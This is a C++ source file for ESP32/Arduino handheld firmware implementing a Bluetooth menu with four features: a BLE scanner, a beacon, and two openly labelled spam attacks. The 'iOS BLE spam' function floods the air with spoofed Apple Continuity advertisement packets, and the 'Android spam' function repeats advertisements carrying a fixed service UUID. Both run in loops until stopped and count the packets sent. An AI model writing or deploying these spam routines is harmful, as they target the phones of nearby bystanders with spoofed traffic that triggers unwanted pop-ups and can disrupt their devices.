#include <Arduino.h>
#include <NimBLEDevice.h>
#include "config.h"
#include "display.h"
#include "menu.h"
#include "pins.h"

static bool bleRunning = false;

void bleScan() {
  Theme& t = gConfig.theme;
  tft.fillScreen(c(t.bg));
  drawTopBar("BLE Scanner");
  drawFooter("back", "", "scan");
  tft.setTextColor(c(t.text2));
  tft.setCursor(4, 28);
  tft.print("Scanning 3s...");
  NimBLEDevice::init("");
  NimBLEScan* pScan = NimBLEDevice::getScan();
  pScan->setActiveScan(true);
  NimBLEScanResults results = pScan->start(3, false);
  tft.fillRect(0, 24, TFT_HEIGHT, TFT_WIDTH - 40, c(t.bg));
  int y = 26;
  for (int i = 0; i < results.getCount() && y < TFT_WIDTH - 16; i++) {
    NimBLEAdvertisedDevice* d = results.getDevice(i);
    tft.setCursor(4, y);
    tft.setTextColor(c(t.text));
    String nm = d->haveName() ? d->getName().c_str() : d->getAddress().toString().c_str();
    tft.print(nm.substring(0,22));
    tft.setCursor(TFT_HEIGHT - 28, y);
    tft.setTextColor(c(t.accent));
    tft.printf("%d", d->getRSSI());
    y += 13;
  }
  pScan->clearResults();
  while (digitalRead(USER_BTN)) delay(10);
}

// iOS BLE spam - sends fake Continuity packets
void bleSpamIOS() {
  Theme& t = gConfig.theme;
  tft.fillScreen(c(t.bg));
  drawTopBar("iOS BLE Spam");
  drawFooter("stop", "", "");
  tft.setTextColor(c(t.amber));
  tft.setCursor(4, 30);
  tft.print("Spamming iOS devices...");
  tft.setCursor(4, 44);
  tft.setTextColor(c(t.text2));
  tft.print("Press back to stop.");
  NimBLEDevice::init("");
  NimBLEServer* pSrv = NimBLEDevice::createServer();
  NimBLEAdvertising* pAdv = NimBLEDevice::getAdvertising();
  uint8_t payload[] = {0x1E,0xFF,0x4C,0x00,0x12,0x02,0x00,0x01};
  int count = 0;
  while (digitalRead(USER_BTN)) {
    payload[7] = random(0,255);
    NimBLEAdvertisementData adData;
    adData.addData((char*)payload, sizeof(payload));
    pAdv->setAdvertisementData(adData);
    pAdv->start(); delay(50); pAdv->stop();
    count++;
    if (count % 20 == 0) {
      tft.fillRect(4, 58, TFT_HEIGHT - 8, 10, c(t.bg));
      tft.setCursor(4, 58);
      tft.setTextColor(c(t.green));
      tft.printf("Sent: %d", count);
    }
  }
  NimBLEDevice::deinit(true);
}

void bleBeacon() {
  Theme& t = gConfig.theme;
  tft.fillScreen(c(t.bg));
  drawTopBar("BLE Beacon");
  drawFooter("stop", "", "");
  NimBLEDevice::init(t.fwName);
  NimBLEAdvertising* pAdv = NimBLEDevice::getAdvertising();
  pAdv->addServiceUUID("180D");
  pAdv->setScanResponse(true);
  pAdv->start();
  tft.setCursor(4, 30);
  tft.setTextColor(c(t.green));
  tft.print("Beacon broadcasting!");
  tft.setCursor(4, 44);
  tft.setTextColor(c(t.accent));
  tft.printf("Name: %s", t.fwName);
  tft.setCursor(4, 58);
  tft.setTextColor(c(t.text2));
  tft.print("Press back to stop.");
  while (digitalRead(USER_BTN)) delay(100);
  pAdv->stop();
  NimBLEDevice::deinit(true);
}

void bleSpamAndroid() {
  Theme& t = gConfig.theme;
  tft.fillScreen(c(t.bg));
  drawTopBar("Android BLE Spam");
  drawFooter("stop", "", "");
  tft.setCursor(4, 30);
  tft.setTextColor(c(t.amber));
  tft.print("Spamming Android...");
  NimBLEDevice::init("");
  NimBLEAdvertising* pAdv = NimBLEDevice::getAdvertising();
  int count = 0;
  while (digitalRead(USER_BTN)) {
    NimBLEAdvertisementData adData;
    uint8_t pl[] = {0x03,0x03,0xF5,0xFE};
    adData.addData((char*)pl, sizeof(pl));
    pAdv->setAdvertisementData(adData);
    pAdv->start(); delay(40); pAdv->stop();
    count++;
    if (count % 25 == 0) {
      tft.fillRect(4, 44, TFT_HEIGHT - 8, 10, c(t.bg));
      tft.setCursor(4, 44);
      tft.setTextColor(c(t.green));
      tft.printf("Packets: %d", count);
    }
  }
  NimBLEDevice::deinit(true);
}

MenuItem bleMenuItems[] = {
  {"[S]", "BLE scanner",     bleScan},
  {"[I]", "iOS BLE spam",    bleSpamIOS},
  {"[A]", "Android spam",    bleSpamAndroid},
  {"[B]", "BLE beacon",      bleBeacon},
};
Menu bleMenu = {"Bluetooth BLE", bleMenuItems, 4, 0, 0};
